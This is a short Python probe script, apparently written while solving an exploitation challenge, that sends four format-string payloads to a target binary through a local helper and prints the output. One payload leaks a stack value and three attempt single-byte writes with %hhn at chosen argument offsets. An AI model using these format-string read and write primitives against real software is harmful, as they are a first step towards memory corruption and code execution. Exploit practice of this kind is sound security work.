#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner import run_payload

tests = [
    ("arg170_read", b"%170$p"),
    ("arg170_hhn_count1", b"A%170$hhn"),
    ("arg145_hhn_count1", b"A%145$hhn"),
    ("arg151_hhn_count1", b"A%151$hhn"),
]

print("=== NONCE:WRITE-PROBE-168-CODEX-01 ===")
for name, payload in tests:
    rc, out, err = run_payload(payload)
    print(f"=== {name} rc={rc} ===")
    print(out.decode("latin-1", "replace")[:400])
    if err:
        print("ERR", err.decode("latin-1", "replace")[:400])
